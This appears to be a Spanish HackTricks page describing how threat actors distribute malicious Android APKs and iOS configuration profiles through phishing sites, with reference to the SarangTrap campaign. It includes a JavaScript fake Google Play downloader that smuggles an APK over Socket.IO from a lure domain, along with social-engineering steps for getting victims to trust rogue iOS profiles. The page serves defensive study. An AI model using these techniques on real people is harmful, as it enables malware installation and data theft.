# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing móvil y distribución de aplicaciones maliciosas (Android e iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Esta página aborda las técnicas que usan los actores de amenazas para distribuir **APK maliciosos de Android** y **perfiles de configuración móvil de iOS** mediante phishing (SEO, ingeniería social, tiendas falsas, aplicaciones de citas, etc.).
> El material está adaptado de la campaña SarangTrap, expuesta por Zimperium zLabs (2025), y de otras investigaciones públicas.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Flujo de ataque

1. **Infraestructura de SEO/phishing**
   * Registrar decenas de dominios parecidos (citas, almacenamiento compartido en la nube, servicio de automóviles…).  
     – Usar palabras clave en el idioma local y emojis en el elemento `<title>` para posicionarse en Google.  
     – Alojar *tanto* instrucciones de instalación para Android (`.apk`) como para iOS en la misma página de destino.
2. **Descarga de primera etapa**
   * Android: enlace directo a un APK *sin firmar* o de una «tienda de terceros».  
   * iOS: `itms-services://` o un enlace HTTPS normal a un perfil **mobileconfig** malicioso (véase más abajo).
3. **Comportamiento posterior a la instalación en Android**
   * La ejecución controlada por C2, el abuso de permisos, las técnicas para eludir las protecciones contra droppers, la recopilación en segundo plano y otros comportamientos de malware posteriores a la instalación se abordan en la página dedicada a la posexplotación de malware en Android que aparece más abajo.
4. **Técnica de distribución para iOS**
   * Un único **perfil de configuración móvil** puede solicitar `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration`, etc., para inscribir el dispositivo en una supervisión similar a la de «MDM».  
   * Instrucciones de ingeniería social:
     1. Abrir Ajustes ➜ *Perfil descargado*.
     2. Tocar *Instalar* tres veces (con capturas de pantalla en la página de phishing).  
     3. Confiar en el perfil sin firmar ➜ el atacante obtiene permisos para acceder a *Contactos* y *Fotos* sin revisión de la App Store.
5. **Contenido de Web Clip en iOS (icono de una aplicación de phishing)**
   * Las cargas útiles `com.apple.webClip.managed` pueden **anclar una URL de phishing a la pantalla de inicio** con un icono y una etiqueta de marca.
   * Los Web Clips pueden ejecutarse en **pantalla completa** (ocultan la interfaz del navegador) y configurarse como **no eliminables**, obligando a la víctima a borrar el perfil para quitar el icono.<sup>[[3]](#references)</sup>
6. **Capa de red**
   * HTTP sin cifrar, a menudo en el puerto 80 con una cabecera HOST como `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (sin TLS → fácil de detectar).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Malware de Android: postexplotación

Para conocer las técnicas de malware para Android posteriores a la instalación, como C2, el abuso de Accesibilidad, las superposiciones, la automatización de ATS, la carga escalonada de DEX, los SMS prémium y la persistencia, consulta:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Suplantación de APK mediante Socket.IO/WebSocket + páginas falsas de Google Play

Los atacantes sustituyen cada vez más los enlaces estáticos a APK por un canal Socket.IO/WebSocket integrado en señuelos que parecen páginas de Google Play. Esto oculta la URL de la carga útil, elude los filtros de URL/extensión y mantiene una experiencia de instalación realista.<sup>[[2]](#references)[[4]](#references)</sup>

Flujo típico del cliente observado en la práctica:

<details>
<summary>Descargador falso de Google Play con Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Por qué elude los controles básicos:
- No se expone ninguna URL estática de APK; la carga útil se reconstruye en memoria a partir de tramas WebSocket.
- Los filtros de URL/MIME/extensión que bloquean respuestas .apk directas pueden pasar por alto los datos binarios tunelizados mediante WebSockets/Socket.IO.
- Los rastreadores y entornos aislados de análisis de URL que no ejecutan WebSockets no recuperarán la carga útil.

Consulta también las técnicas y herramientas de WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [El lado oscuro del romance: campaña de extorsión SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Configuración de cargas útiles de Web Clips para dispositivos Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Troyano bancario que ataca a usuarios de Android de Indonesia y Vietnam](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
